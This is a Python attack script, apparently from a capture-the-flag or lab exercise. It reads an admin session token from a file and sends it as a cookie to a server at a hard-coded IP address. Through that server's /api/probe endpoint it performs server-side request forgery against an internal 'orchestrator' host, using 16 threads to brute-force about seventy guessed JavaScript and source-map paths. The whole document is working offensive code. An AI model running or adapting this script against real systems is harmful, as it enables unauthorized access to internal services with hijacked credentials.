import json,urllib.request,urllib.error,concurrent.futures,time
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
names=["app","main","index","bundle","server","api","routes","internal","internal-app","internal_app","edge","edge-app","edge_app","backoffice","back-office","backoffice-app","backoffice_admin","admin","admin-app","admin_app","room","rooms","room-app","room_app","decisions","decision","decisions-app","decisions-app","boardroom","warroom","war-room","situation-room","control-room","console","dashboard","panel","control","operator","operators","invite","invites","invite-service","invite_service","renderer","worker","renderer-worker","orchestrator","auth","session","flag","secret","vault","sanctum","hq","executive","proof","key","keys","room-key","room_key","decision-engine","engine","policy","policies","rules","runtime","config","settings","app.min","app.debug","app.local","app.preview"]
exts=[".js.map",".js",".map",".min.js.map"]
paths=sorted(set("/assets/"+n+e for n in names for e in exts))
def probe(p):
    body=json.dumps({"url":"http://orchestrator:9000"+p}).encode()
    for _ in range(4):
        req=urllib.request.Request(B+"/api/probe",data=body,headers={"Content-Type":"application/json","Cookie":"ct_session="+ADMIN})
        try:
            with urllib.request.urlopen(req,timeout=25) as r: raw=r.read().decode(errors="replace")
            j=json.loads(raw)
            if "error" in j:
                e=str(j["error"])
                if "operator role" in e or "timed out" in e.lower(): time.sleep(0.3); continue
                return p,"err",e[:100]
            return p,j.get("status"),(j.get("body") or "")[:300]
        except urllib.error.HTTPError as e:
            time.sleep(0.3)
        except Exception:
            time.sleep(0.3)
    return p,"err","retries"
print("paths",len(paths),flush=True)
with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for p,st,b in ex.map(probe,paths):
        if st!=404:
            print("HIT",st,p,repr(b[:250]),flush=True)
print("DONE",flush=True)
